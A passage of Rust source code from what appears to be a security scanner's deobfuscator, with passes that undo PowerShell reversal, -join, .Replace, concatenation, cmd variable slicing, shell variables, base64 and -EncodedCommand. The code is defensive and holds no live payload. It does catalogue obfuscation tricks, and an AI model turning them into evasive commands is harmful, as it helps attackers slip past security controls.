            // Skip optional alignment/format specifiers up to '}'
            while j < n && chars[j] != '}' && chars[j] != '{' {
                j += 1;
            }
            if j < n && chars[j] == '}' && !idx_str.is_empty() {
                if let Ok(idx) = idx_str.parse::<usize>() {
                    if let Some(arg) = args.get(idx) {
                        if out.len() + arg.len() > max_len {
                            return None;
                        }
                        out.push_str(arg);
                        replaced_any = true;
                        i = j + 1;
                        continue;
                    }
                }
            }
        } else if chars[i] == '}' && i + 1 < n && chars[i + 1] == '}' {
            out.push('}');
            i += 2;
            continue;
        }
        out.push(chars[i]);
        i += 1;
    }

    if replaced_any { Some(out) } else { None }
}

// ============================================================================
// Pass D: String Ops (Reversal, .Replace, -join, Concatenation)
// ============================================================================

fn pass_string_ops(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let s1 = fold_ps_reverse_slice(input, signals);
    let s2 = fold_posix_rev(&s1, signals);
    let s3 = fold_string_replace(&s2, signals, max_len);
    let s4 = fold_ps_join(&s3, signals, max_len);
    let s5 = fold_string_concat(&s4, signals, max_len);
    if s5.len() > max_len {
        truncate_utf8(&s5, max_len).0.to_string()
    } else {
        s5
    }
}

/// Fold PowerShell string reversal: `'bs.golsys'[-1..-9] -join ''` or `-join 'bs.golsys'[-1..-9]`.
fn fold_ps_reverse_slice(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains("[-1..-") {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        // Optional leading `-join `
        let mut cur = i;
        let has_leading_join = starts_with_ignore_ascii_case(&input[cur..], "-join");
        if has_leading_join {
            cur += 5;
            while cur < n && bytes[cur].is_ascii_whitespace() {
                cur += 1;
            }
        }
        if cur < n && (bytes[cur] == b'\'' || bytes[cur] == b'"') {
            if let Some((lit, after_lit)) = read_quoted_literal(input, cur) {
                if input[after_lit..].starts_with("[-1..-") {
                    let br_limit = (after_lit + 48).min(n);
                    if let Some(close_br) = bytes[after_lit..br_limit].iter().position(|&b| b == b']') {
                        let mut end_idx = after_lit + close_br + 1;
                        // Consume optional trailing `-join ''` / `-join ""`
                        let mut k = end_idx;
                        while k < n && bytes[k].is_ascii_whitespace() {
                            k += 1;
                        }
                        if starts_with_ignore_ascii_case(&input[k..], "-join") {
                            k += 5;
                            while k < n && bytes[k].is_ascii_whitespace() {
                                k += 1;
                            }
                            if k < n && (bytes[k] == b'\'' || bytes[k] == b'"') {
                                if let Some((sep, after_sep)) = read_quoted_literal(input, k) {
                                    if sep.is_empty() {
                                        end_idx = after_sep;
                                    }
                                }
                            }
                        }
                        let reversed: String = lit.chars().rev().collect();
                        found = true;
                        out.push('"');
                        out.push_str(&escape_dq(&reversed));
                        out.push('"');
                        i = end_idx;
                        continue;
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::StringReverse);
    }
    out
}

/// Fold POSIX `echo '...' | rev` / `printf '...' | rev`.
fn fold_posix_rev(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("| rev") && !lower.contains("|rev") {
        return input.to_string();
    }

    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        let kw_len = if starts_with_ignore_ascii_case(&input[i..], "echo") {
            Some(4)
        } else if starts_with_ignore_ascii_case(&input[i..], "printf") {
            Some(6)
        } else {
            None
        };

        if let Some(klen) = kw_len {
            let before_ok = i == 0 || !bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + klen < n && bytes[i + klen].is_ascii_whitespace();
            if before_ok && after_ok {
                let mut k = i + klen;
                // Skip simple flags like -n or -e
                loop {
                    while k < n && bytes[k].is_ascii_whitespace() {
                        k += 1;
                    }
                    if k + 2 <= n && bytes[k] == b'-' && bytes[k + 1].is_ascii_alphabetic() {
                        while k < n && !bytes[k].is_ascii_whitespace() {
                            k += 1;
                        }
                    } else {
                        break;
                    }
                }
                if k < n && (bytes[k] == b'\'' || bytes[k] == b'"') {
                    if let Some((lit, after_lit)) = read_quoted_literal(input, k) {
                        let mut p = after_lit;
                        while p < n && bytes[p].is_ascii_whitespace() {
                            p += 1;
                        }
                        if p < n && bytes[p] == b'|' {
                            p += 1;
                            while p < n && bytes[p].is_ascii_whitespace() {
                                p += 1;
                            }
                            if starts_with_ignore_ascii_case(&input[p..], "rev")
                                && (p + 3 == n || !bytes[p + 3].is_ascii_alphanumeric())
                            {
                                let reversed: String = lit.chars().rev().collect();
                                found = true;
                                out.push_str(&reversed);
                                i = p + 3;
                                continue;
                            }
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::StringReverse);
    }
    out
}

/// Fold `"foo_bar".Replace("_", ".")` and `"foo_bar" -replace "_", "."`.
fn fold_string_replace(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains(".replace(") && !lower.contains("-replace") {
        return input.to_string();
    }

    let parens = ParenIndex::build(input);
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            if let Some((mut val, mut pos)) = read_quoted_literal(input, i) {
                let mut changed_here = false;
                loop {
                    let save = pos;
                    while pos < n && bytes[pos].is_ascii_whitespace() {
                        pos += 1;
                    }
                    if starts_with_ignore_ascii_case(&input[pos..], ".replace(") {
                        let open = pos + 8; // '('
                        if let Some(close) = parens.close_of(open) {
                            if let Some((old, new)) = parse_two_string_args(&input[open + 1..close]) {
                                if !old.is_empty() && val.len() + new.len() * 4 <= max_len {
                                    val = val.replace(&old, &new);
                                    changed_here = true;
                                    pos = close + 1;
                                    continue;
                                }
                            }
                        }
                    } else if starts_with_ignore_ascii_case(&input[pos..], "-replace")
                        && (pos + 8 == n || !bytes[pos + 8].is_ascii_alphanumeric())
                    {
                        let mut k = pos + 8;
                        while k < n && bytes[k].is_ascii_whitespace() {
                            k += 1;
                        }
                        if k < n && (bytes[k] == b'"' || bytes[k] == b'\'') {
                            if let Some((old, after_old)) = read_quoted_literal(input, k) {
                                let mut m = after_old;
                                while m < n && bytes[m].is_ascii_whitespace() {
                                    m += 1;
                                }
                                if m < n && bytes[m] == b',' {
                                    m += 1;
                                    while m < n && bytes[m].is_ascii_whitespace() {
                                        m += 1;
                                    }
                                    if m < n && (bytes[m] == b'"' || bytes[m] == b'\'') {
                                        if let Some((new, after_new)) = read_quoted_literal(input, m) {
                                            if !old.is_empty() && val.len() + new.len() * 4 <= max_len {
                                                val = replace_ascii_case_insensitive(&val, &old, &new);
                                                changed_here = true;
                                                pos = after_new;
                                                continue;
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                    pos = save;
                    break;
                }
                if changed_here {
                    found = true;
                    out.push('"');
                    out.push_str(&escape_dq(&val));
                    out.push('"');
                    i = pos;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::StringReplace);
    }
    out
}

fn replace_ascii_case_insensitive(haystack: &str, needle: &str, replacement: &str) -> String {
    if needle.is_empty() {
        return haystack.to_string();
    }
    let hay_lower = haystack.to_ascii_lowercase();
    let nee_lower = needle.to_ascii_lowercase();
    // Guard against length mismatch on weird non-ASCII case folding
    if hay_lower.len() != haystack.len() || nee_lower.len() != needle.len() {
        return haystack.replace(needle, replacement);
    }
    let mut out = String::with_capacity(haystack.len());
    let mut start = 0;
    while let Some(pos) = hay_lower[start..].find(&nee_lower) {
        let abs = start + pos;
        out.push_str(&haystack[start..abs]);
        out.push_str(replacement);
        start = abs + needle.len();
    }
    out.push_str(&haystack[start..]);
    out
}

fn parse_two_string_args(s: &str) -> Option<(String, String)> {
    let bytes = s.as_bytes();
    let n = bytes.len();
    let mut k = 0;
    while k < n && bytes[k].is_ascii_whitespace() {
        k += 1;
    }
    let (a, mut p) = read_quoted_literal(s, k)?;
    while p < n && bytes[p].is_ascii_whitespace() {
        p += 1;
    }
    if p >= n || bytes[p] != b',' {
        return None;
    }
    p += 1;
    while p < n && bytes[p].is_ascii_whitespace() {
        p += 1;
    }
    let (b, mut end) = read_quoted_literal(s, p)?;
    while end < n && bytes[end].is_ascii_whitespace() {
        end += 1;
    }
    if end == n { Some((a, b)) } else { None }
}

/// Fold PowerShell `-join` arrays: `("a","b") -join ""`, `-join @('h','t','t','p')`, `[string]::Join("", ...)`.
fn fold_ps_join(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("-join") && !lower.contains("::join(") {
        return input.to_string();
    }

    let parens = ParenIndex::build(input);
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found_char_join = false;
    let mut found_str_concat = false;

    while i < n {
        // `[string]::Join("", @("a","b"))` or `[System.String]::Join('', ("a","b"))`
        let join_prefix_len = if starts_with_ignore_ascii_case(&input[i..], "[string]::join(") {
            Some("[string]::join".len())
        } else if starts_with_ignore_ascii_case(&input[i..], "[system.string]::join(") {
            Some("[system.string]::join".len())
        } else {
            None
        };
        if let Some(jplen) = join_prefix_len {
            let open = i + jplen;
            if let Some(close) = parens.close_of(open) {
                let inner = &input[open + 1..close];
                let inner_bytes = inner.as_bytes();
                let mut k = 0;
                while k < inner_bytes.len() && inner_bytes[k].is_ascii_whitespace() {
                    k += 1;
                }
                if let Some((sep, mut p)) = read_quoted_literal(inner, k) {
                    while p < inner_bytes.len() && inner_bytes[p].is_ascii_whitespace() {
                        p += 1;
                    }
                    if p < inner_bytes.len() && inner_bytes[p] == b',' {
                        p += 1;
                        while p < inner_bytes.len() && inner_bytes[p].is_ascii_whitespace() {
                            p += 1;
                        }
                        if p < inner_bytes.len() && inner_bytes[p] == b'@' {
                            p += 1;
                        }
                        let list_str = if p < inner_bytes.len() && inner_bytes[p] == b'(' {
                            parens
                                .close_of(open + 1 + p)
                                .filter(|&c| c <= close)
                                .map(|c| &input[open + 1 + p + 1..c])
                        } else {
                            Some(&inner[p..])
                        };
                        if let Some(ls) = list_str {
                            if let Some(items) = parse_quoted_list(ls) {
                                let joined = items.join(&sep);
                                if joined.len() <= max_len {
                                    if items.iter().all(|x| x.len() == 1) {
                                        found_char_join = true;
                                    } else {
                                        found_str_concat = true;
                                    }
                                    out.push('"');
                                    out.push_str(&escape_dq(&joined));
                                    out.push('"');
                                    i = close + 1;
                                    continue;
                                }
                            }
                        }
                    }
                }
            }
        }

        // Unary prefix `-join ("a","b")` or `-join @('a','b')`
        if starts_with_ignore_ascii_case(&input[i..], "-join")
            && (i + 5 == n || !bytes[i + 5].is_ascii_alphanumeric())
        {
            let mut k = i + 5;
            while k < n && bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            if k < n && bytes[k] == b'@' {
                k += 1;
            }
            if k < n && bytes[k] == b'(' {
                if let Some(close) = parens.close_of(k) {
                    if let Some(items) = parse_quoted_list(&input[k + 1..close]) {
                        let joined = items.concat();
                        if joined.len() <= max_len {
                            if items.iter().all(|x| x.len() == 1) {
                                found_char_join = true;
                            } else {
                                found_str_concat = true;
                            }
                            out.push('"');
                            out.push_str(&escape_dq(&joined));
                            out.push('"');
                            i = close + 1;
                            continue;
                        }
                    }
                }
            }
        }

        // Binary `("a","b") -join ""` or `@("a","b") -join ''`
        let arr_start = if bytes[i] == b'@' && i + 1 < n && bytes[i + 1] == b'(' {
            Some(i + 1)
        } else if bytes[i] == b'(' {
            Some(i)
        } else {
            None
        };
        if let Some(open) = arr_start {
            if let Some(close) = parens.close_of(open) {
                let mut k = close + 1;
                while k < n && bytes[k].is_ascii_whitespace() {
                    k += 1;
                }
                if starts_with_ignore_ascii_case(&input[k..], "-join")
                    && (k + 5 == n || !bytes[k + 5].is_ascii_alphanumeric())
                {
                    let mut m = k + 5;
                    while m < n && bytes[m].is_ascii_whitespace() {
                        m += 1;
                    }
                    if m < n && (bytes[m] == b'"' || bytes[m] == b'\'') {
                        if let Some((sep, after_sep)) = read_quoted_literal(input, m) {
                            if let Some(items) = parse_quoted_list(&input[open + 1..close]) {
                                let joined = items.join(&sep);
                                if joined.len() <= max_len {
                                    if items.iter().all(|x| x.len() == 1) {
                                        found_char_join = true;
                                    } else {
                                        found_str_concat = true;
                                    }
                                    out.push('"');
                                    out.push_str(&escape_dq(&joined));
                                    out.push('"');
                                    i = after_sep;
                                    continue;
                                }
                            }
                        }
                    }
                }
            }
        }

        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found_char_join {
        push_unique(signals, ObfuscationKind::CharCodeJoin);
    }
    if found_str_concat {
        push_unique(signals, ObfuscationKind::StringConcat);
    }
    out
}

fn parse_quoted_list(inner: &str) -> Option<Vec<String>> {
    let bytes = inner.as_bytes();
    let n = bytes.len();
    let mut pos = 0;
    let mut items = Vec::new();

    loop {
        while pos < n && bytes[pos].is_ascii_whitespace() {
            pos += 1;
        }
        if pos >= n {
            break;
        }
        let (lit, next) = read_quoted_literal(inner, pos)?;
        items.push(lit);
        pos = next;
        while pos < n && bytes[pos].is_ascii_whitespace() {
            pos += 1;
        }
        if pos < n {
            if bytes[pos] == b',' {
                pos += 1;
            } else {
                return None;
            }
        }
    }

    if items.len() >= 2 { Some(items) } else { None }
}

/// Fold string concatenations: `"a" + "b" + 'c'` -> `"abc"`.
fn fold_string_concat(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    if !input.contains('+') {
        return input.to_string();
    }

    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            if let Some((mut acc, mut pos)) = read_quoted_literal(input, i) {
                let mut joined_count = 0usize;
                loop {
                    let save = pos;
                    while pos < n && bytes[pos].is_ascii_whitespace() {
                        pos += 1;
                    }
                    if pos < n && bytes[pos] == b'+' {
                        pos += 1;
                        while pos < n && bytes[pos].is_ascii_whitespace() {
                            pos += 1;
                        }
                        if pos < n && (bytes[pos] == b'"' || bytes[pos] == b'\'') {
                            if let Some((rhs, next_p)) = read_quoted_literal(input, pos) {
                                if acc.len() + rhs.len() <= max_len {
                                    acc.push_str(&rhs);
                                    joined_count += 1;
                                    pos = next_p;
                                    continue;
                                }
                            }
                        }
                    }
                    pos = save;
                    break;
                }
                if joined_count > 0 {
                    found = true;
                    out.push('"');
                    out.push_str(&escape_dq(&acc));
                    out.push('"');
                    i = pos;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::StringConcat);
    }
    out
}

// ============================================================================
// Pass E: Variable Propagation & cmd Env-Var Slicing
// ============================================================================

fn pass_variables_and_env(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let s1 = fold_cmd_env_vars(input, signals, max_len);
    let s2 = fold_shell_variables(&s1, signals, max_len);
    if s2.len() > max_len {
        truncate_utf8(&s2, max_len).0.to_string()
    } else {
        s2
    }
}

fn default_windows_env(name_upper: &str) -> Option<&'static str> {
    match name_upper {
        "COMSPEC" => Some(r"C:\Windows\system32\cmd.exe"),
        "SYSTEMROOT" | "WINDIR" => Some(r"C:\Windows"),
        "PUBLIC" => Some(r"C:\Users\Public"),
        "PATHEXT" => Some(".COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC"),
        "PROGRAMDATA" => Some(r"C:\ProgramData"),
        _ => None,
    }
}

fn fold_cmd_env_vars(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    if !input.contains('%') && !input.contains('!') {
        return input.to_string();
    }

    // Collect `set var=val` / `set "var=val"` assignments
    let mut vars: HashMap<String, String> = HashMap::new();
    for segment in input.split(['&', '\n', '\r']) {
        let trimmed = segment.trim();
        let lower = trimmed.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix("set ") {
            let orig_rest = trimmed[trimmed.len() - rest.len()..].trim();
            let clean = orig_rest
                .strip_prefix('"')
                .and_then(|s| s.strip_suffix('"'))
                .unwrap_or(orig_rest);
            if let Some((k, v)) = clean.split_once('=') {
                let key = k.trim().to_ascii_uppercase();
                if !key.is_empty()
                    && key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                    && vars.len() < MAX_VARIABLES
                {
                    vars.insert(key, v.to_string());
                }
            }
        }
    }

    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut folded_var = false;
    let mut folded_slice = false;

    while i < n {
        if bytes[i] == b'%' || bytes[i] == b'!' {
            let delim = bytes[i];
            let end_limit = (i + 1 + 66).min(n);
            if let Some(rel_end) = bytes[i + 1..end_limit].iter().position(|&b| b == delim) {
                let inner = &input[i + 1..i + 1 + rel_end];
                if !inner.is_empty() && inner.len() <= 64 && !inner.contains(' ') {
                    if let Some((var_name, slice_spec)) = inner.split_once(":~") {
                        let key = var_name.to_ascii_uppercase();
                        let val_opt = vars
                            .get(&key)
                            .map(|s| s.as_str())
                            .or_else(|| default_windows_env(&key));
                        if let Some(val) = val_opt {
                            if let Some(sliced) = apply_cmd_slice(val, slice_spec) {
                                if out.len() + sliced.len() <= max_len {
                                    out.push_str(&sliced);
                                    folded_slice = true;
                                    i += rel_end + 2;
                                    continue;
                                }
                            }
                        }
                    } else if inner.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                        let key = inner.to_ascii_uppercase();
                        if let Some(val) = vars.get(&key) {
                            if out.len() + val.len() <= max_len {
                                out.push_str(val);
                                folded_var = true;
                                i += rel_end + 2;
                                continue;
                            }
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if folded_slice {
        push_unique(signals, ObfuscationKind::EnvVarSlice);
    }
    if folded_var {
        push_unique(signals, ObfuscationKind::VariableFold);
    }
    out
}

fn apply_cmd_slice(val: &str, spec: &str) -> Option<String> {
    let chars: Vec<char> = val.chars().collect();
    let len = chars.len() as isize;
    let (start_s, len_s_opt) = match spec.split_once(',') {
        Some((a, b)) => (a, Some(b)),
        None => (spec, None),
    };
    let start_raw: isize = start_s.parse().ok()?;
    let start = if start_raw < 0 {
        (len + start_raw).max(0)
    } else {
        start_raw.min(len)
    };
    let end = match len_s_opt {
        None => len,
        Some(ls) => {
            let l: isize = ls.parse().ok()?;
            if l < 0 {
                (len + l).max(start)
            } else {
                (start + l).min(len)
            }
        }
    };
    if end < start {
        return None;
    }
    Some(chars[start as usize..end as usize].iter().collect())
}

fn fold_shell_variables(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    if !input.contains('$') {
        return input.to_string();
    }

    // Collect simple static assignments (`$a = "val"`, `a="val"`, `a=val`) in order
    let mut vars: HashMap<String, String> = HashMap::new();
    let mut assign_ranges: Vec<(usize, usize)> = Vec::new();

    // Split by `;` and newlines while tracking byte offsets
    let mut offset = 0;
    for part in input.split([';', '\n', '\r']) {
        let part_start = offset;
        let part_end = offset + part.len();
        offset = part_end + 1;

        let trimmed = part.trim();
        let trimmed_clean = trimmed.strip_prefix("export ").unwrap_or(trimmed).trim();

        // PowerShell assignment: `$var = "lit"` or `$var = 'lit'` or `$var += "lit"`
        if let Some(after_dollar) = trimmed_clean.strip_prefix('$') {
            let name_len = after_dollar
                .bytes()
                .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
                .count();
            if name_len > 0 {
                let name = after_dollar[..name_len].to_ascii_lowercase();
                let rest = after_dollar[name_len..].trim_start();
                let (is_append, rhs_opt) = if let Some(r) = rest.strip_prefix("+=") {
                    (true, Some(r.trim()))
                } else if let Some(r) = rest.strip_prefix('=') {
                    (false, Some(r.trim()))
                } else {
                    (false, None)
                };
                if let Some(rhs) = rhs_opt {
                    if let Some((val, end_pos)) = read_quoted_literal(rhs, 0) {
                        if rhs[end_pos..].trim().is_empty() && vars.len() < MAX_VARIABLES {
                            if is_append {
                                if let Some(existing) = vars.get_mut(&name) {
                                    if existing.len() + val.len() <= 2048 {
                                        existing.push_str(&val);
                                    }
                                } else {
                                    vars.insert(name, val);
                                }
                            } else {
                                vars.insert(name, val);
                            }
                            assign_ranges.push((part_start, part_end));
                        }
                    }
                }
            }
        } else if !trimmed_clean.is_empty() {
            // POSIX assignment: `var=val` or `var="val"` or `var='val'`
            let name_len = trimmed_clean
                .bytes()
                .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
                .count();
            if name_len > 0
                && trimmed_clean.as_bytes()[0].is_ascii_alphabetic()
                && trimmed_clean.as_bytes().get(name_len) == Some(&b'=')
            {
                let name = trimmed_clean[..name_len].to_string();
                let rhs = &trimmed_clean[name_len + 1..];
                let val_opt = if rhs.starts_with('"') || rhs.starts_with('\'') {
                    read_quoted_literal(rhs, 0)
                        .and_then(|(v, end_p)| if rhs[end_p..].trim().is_empty() { Some(v) } else { None })
                } else if !rhs.is_empty()
                    && !rhs.contains(char::is_whitespace)
                    && !rhs.contains('$')
                    && !rhs.contains('(')
                {
                    Some(rhs.to_string())
                } else {
                    None
                };
                if let Some(val) = val_opt {
                    if vars.len() < MAX_VARIABLES && val.len() <= 2048 {
                        vars.insert(name.to_ascii_lowercase(), val);
                        assign_ranges.push((part_start, part_end));
                    }
                }
            }
        }
    }

    if vars.is_empty() {
        return input.to_string();
    }

    // Substitute variable references outside assignment statements and outside single quotes
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut folded_any = false;

    let mut range_idx = 0usize;
    while i < n {
        while range_idx < assign_ranges.len() && assign_ranges[range_idx].1 <= i {
            range_idx += 1;
        }
        let in_assign = assign_ranges
            .get(range_idx)
            .is_some_and(|&(s, e)| i >= s && i < e);
        let ch = input[i..].chars().next().unwrap();

        if ch == '\'' && !in_double {
            in_single = !in_single;
            out.push(ch);
            i += 1;
            continue;
        }
        if ch == '"' && !in_single {
            in_double = !in_double;
            out.push(ch);
            i += 1;
            continue;
        }

        if !in_assign && !in_single && ch == '$' && i + 1 < n {
            // Check `${name}` or `$name` (bounded scan so unclosed `${` stays linear).
            let (name_slice, end_idx) = if bytes[i + 1] == b'{' {
                let brace_limit = (i + 2 + 128).min(n);
                if let Some(rel) = bytes[i + 2..brace_limit].iter().position(|&b| b == b'}') {
                    (&input[i + 2..i + 2 + rel], i + 2 + rel + 1)
                } else {
                    ("", i + 1)
                }
            } else {
                let mut k = i + 1;
                while k < n && (bytes[k].is_ascii_alphanumeric() || bytes[k] == b'_') {
                    k += 1;
                }
                (&input[i + 1..k], k)
            };

            if !name_slice.is_empty() {
                let key = name_slice.to_ascii_lowercase();
                if let Some(val) = vars.get(&key) {
                    if out.len() + val.len() + 2 <= max_len {
                        // Look around: if used in `+` expression outside quotes, emit quoted literal
                        // so string concat folds it cleanly; otherwise emit raw value.
                        let next_non_ws = input[end_idx..].trim_start().as_bytes().first().copied();
                        let prev_non_ws = out.trim_end().as_bytes().last().copied();
                        let in_concat = !in_double && (next_non_ws == Some(b'+') || prev_non_ws == Some(b'+'));
                        if in_concat {
                            out.push('"');
                            out.push_str(&escape_dq(val));
                            out.push('"');
                        } else {
                            out.push_str(val);
                        }
                        folded_any = true;
                        i = end_idx;
                        continue;
                    }
                }
            }
        }

        out.push(ch);
        i += ch.len_utf8();
    }

    if folded_any {
        push_unique(signals, ObfuscationKind::VariableFold);
    }
    out
}

// ============================================================================
// Pass F: Base64 & PowerShell `-EncodedCommand`
// ============================================================================

fn pass_base64(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_b64_bytes: usize,
    max_len: usize,
) -> (String, bool) {
    let (s1, enc_seen) = decode_ps_encoded_command(input, signals, decoded_payloads, max_b64_bytes, max_len);
    let s2 = decode_ps_from_base64(&s1, signals, decoded_payloads, max_b64_bytes, max_len);
    let s3 = decode_posix_base64_pipe(&s2, signals, decoded_payloads, max_b64_bytes, max_len);
    let s4 = decode_posix_xxd_hex_pipe(&s3, signals, decoded_payloads, max_b64_bytes, max_len);
    (s4, enc_seen)
}

fn is_ps_encoded_flag(flag_lower: &str) -> bool {
    let stripped = flag_lower
        .strip_prefix('-')
        .or_else(|| flag_lower.strip_prefix('/'));
    let Some(f) = stripped else { return false };
    if f.is_empty() {
        return false;
    }
    // PowerShell accepts `-ec` and any prefix of `encodedcommand` (`-e`, `-en`, `-enc`, ...)
    f == "ec" || "encodedcommand".starts_with(f)
}

fn decode_ps_encoded_command(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_b64_bytes: usize,
    max_len: usize,
) -> (String, bool) {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("powershell") && !lower.contains("pwsh") {
        return (input.to_string(), false);
    }

    let mut out = String::with_capacity(input.len());
    let mut enc_seen = false;
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;

    // Scan lines/commands starting after powershell/pwsh
    while i < n {
        let is_ps_cmd = (starts_with_ignore_ascii_case(&input[i..], "powershell.exe")
            || starts_with_ignore_ascii_case(&input[i..], "powershell")
            || starts_with_ignore_ascii_case(&input[i..], "pwsh.exe")
            || starts_with_ignore_ascii_case(&input[i..], "pwsh"))
            && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric());

        if is_ps_cmd {
            // Find end of this command statement (newline or `;`)
            let stmt_end = input[i..]
                .find(['\n', '\r', ';'])
                .map(|p| i + p)
                .unwrap_or(n);
            let stmt = &input[i..stmt_end];
            if let Some((replaced, saw_flag)) =
                rewrite_ps_enc_statement(stmt, signals, decoded_payloads, max_b64_bytes, max_len)
            {
                if saw_flag {
                    enc_seen = true;
                }
                out.push_str(&replaced);
                i = stmt_end;
                continue;
            }
        }

        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    (out, enc_seen)
}

fn rewrite_ps_enc_statement(
    stmt: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_b64_bytes: usize,
    max_len: usize,
) -> Option<(String, bool)> {
    // Tokenize keeping byte spans
    let spans = whitespace_token_spans(stmt);
    let mut idx = 0;
    while idx < spans.len() {
        let (s, e) = spans[idx];
        let tok_lower = stmt[s..e].to_ascii_lowercase();
        if is_ps_encoded_flag(&tok_lower) && idx + 1 < spans.len() {
            let (as_, ae) = spans[idx + 1];
            let raw_arg = &stmt[as_..ae];
            let b64_arg = raw_arg
                .trim_matches(|c| c == '"' || c == '\'' || c == ')' || c == ';');
            // Explicit >=3-letter flag (`-enc`, `-encodedcommand`) counts as enc_seen even if truncated
            let explicit_enc = tok_lower.len() >= 4 || tok_lower == "-ec" || tok_lower == "/ec";
            if let Some(decoded) = decode_text_base64(b64_arg, max_b64_bytes, true) {
                push_unique(signals, ObfuscationKind::EncodedCommand);
                push_unique(signals, ObfuscationKind::Base64Decode);
                push_unique(decoded_payloads, decoded.clone());

                let mut rebuilt = String::with_capacity(stmt.len() + decoded.len());
                rebuilt.push_str(&stmt[..s]);
                rebuilt.push_str("-Command ");
                rebuilt.push_str(&decoded);
                rebuilt.push_str(&stmt[ae..]);
                if rebuilt.len() <= max_len {
                    return Some((rebuilt, true));
                }
            } else if explicit_enc {
                push_unique(signals, ObfuscationKind::EncodedCommand);
                return Some((stmt.to_string(), true));
            }
        }
        idx += 1;
    }
    None
}

fn decode_ps_from_base64(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    decoded_payloads: &mut Vec<String>,
    max_b64_bytes: usize,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("frombase64string") {
        return input.to_string();
    }

    let parens = ParenIndex::build(input);
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let n = input.len();
    let mut found = false;

    while i < n {
        if let Some(rel_fb64) = lower[i..].find("frombase64string(") {
            let fb64_abs = i + rel_fb64;
            let open_paren = fb64_abs + "frombase64string".len();
            if let Some(close_paren) = parens.close_of(open_paren) {
                let inner = input[open_paren + 1..close_paren].trim();
                let b64_opt = if inner.starts_with('"') || inner.starts_with('\'') {
                    read_quoted_literal(inner, 0).map(|(v, _)| v)
                } else {
                    Some(inner.to_string())
                };
                if let Some(b64_str) = b64_opt {
                    // Check if preceded closely by `Unicode.GetString(`
                    let ctx_start = floor_char_boundary(input, fb64_abs.saturating_sub(64)).max(i);
                    let prefer_utf16 = lower[ctx_start..fb64_abs].contains("unicode");
                    if let Some(decoded) = decode_text_base64(&b64_str, max_b64_bytes, prefer_utf16) {
                        found = true;
                        push_unique(decoded_payloads, decoded.clone());

                        // Expand wrapper `[System.Text.Encoding]::...GetString([Convert]::FromBase64String(...))` if present
                        let mut replace_start = fb64_abs;
                        if let Some(conv_pos) = lower[ctx_start..fb64_abs]
                            .rfind("[system.convert]::")
                            .or_else(|| lower[ctx_start..fb64_abs].rfind("[convert]::"))
                        {
                            replace_start = ctx_start + conv_pos;
                        }
                        let mut replace_end = close_paren + 1;

